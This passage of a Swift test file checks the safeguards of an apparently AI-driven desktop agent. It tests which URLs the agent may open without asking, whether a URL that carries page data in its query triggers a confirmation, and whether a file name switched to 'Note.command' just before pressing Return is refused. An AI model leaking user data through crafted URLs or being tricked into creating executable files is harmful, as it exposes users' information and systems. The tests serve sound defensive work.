        ("What is new at the zoo", "https://zoo-berlin.de/en/news"),
        ("Show the docs for Swift strings", "https://docs.swift.org/documentation/swift/string"),
        ("How to buy a good bike", "https://shop.com/how-to-buy-a-good-bike"),
        ("Weather in Berlin", "https://weather.com/berlin"),
        ("Contact the shop", "https://shop.com/contact.html"),
        ("Trains on 2026-12-24", "https://www.google.com/search?q=trains+berlin+hamburg+2026-12-24"),
        ("What is on this weekend", "https://www.google.com/search?q=events+berlin+2026-12-26"),
        ("Find a hotel near the station", "https://www.google.com/maps/search/hotel+hauptbahnhof"),
        ("Who was Ada Lovelace", "https://en.wikipedia.org/wiki/Ada_Lovelace"),
        ("Call 0170 1234567 up on the web", "https://duckduckgo.com/?q=01701234567"),
        ("Anything", "https://example.com/"), ("Anything", "https://www.example.com"),
        ("Anything", "https://en.example.com/"), ("Anything", "https://support.example.com/en/index.html"),
    ])
    func ordinaryAddressesOpen(request: String, address: String) { #expect(!Self.asks(address, request: request)) }

    @Test func aLinkOnTheScreenMayAlsoBeOpened() async {
        let address = "https://news.com/2026/anna-mueller-wins-the-race?id=123456"
        let mac = FakeMac().add("link", AXNode(role: "AXLink", title: "Read", url: URL(string: address)))
        let user = TestUser()
        let model = FakeModelAPI(replies: [
            [.toolRequest(ToolRequest(id: "1", name: "open_url", arguments: #"{"url":"\#(address)"}"#))],
            [.text("Done")], [.text("Done")],
        ])
        let turn = Turn(conversation: UUID(), instructions: "", messages: [Message(.user, "Read the news")])
        do {
            for try await _ in LiveTaskPilot(mac, user: user).run(turn, on: .api(model)) {}
        } catch { Issue.record(error) }
        #expect(mac[\.openedURLs].map(\.absoluteString) == [address])
        #expect(user.confirmations.isEmpty)
        // But the site is not visited by that.
        #expect(Self.asks("https://news.com/?d=anna-mueller-berlin", request: "Read the news"))
    }
}

@Test func aNameThatChangesRightBeforeReturnIsNotTaken() async {
    let mac = FakeMac(app: "com.apple.finder").add("name", AXNode(role: "AXTextField", title: "name", value: "Note"))
    mac.setFocus("name")
    let tools = LiveTaskPilot(mac) { _, _ in
        mac.update("name") { $0.value = "Note.command" }
        return nil
    }.tools
    #expect(await tools.act { _ in .press("return") }.outcome != .done)
    #expect(mac[\.events].isEmpty)
}
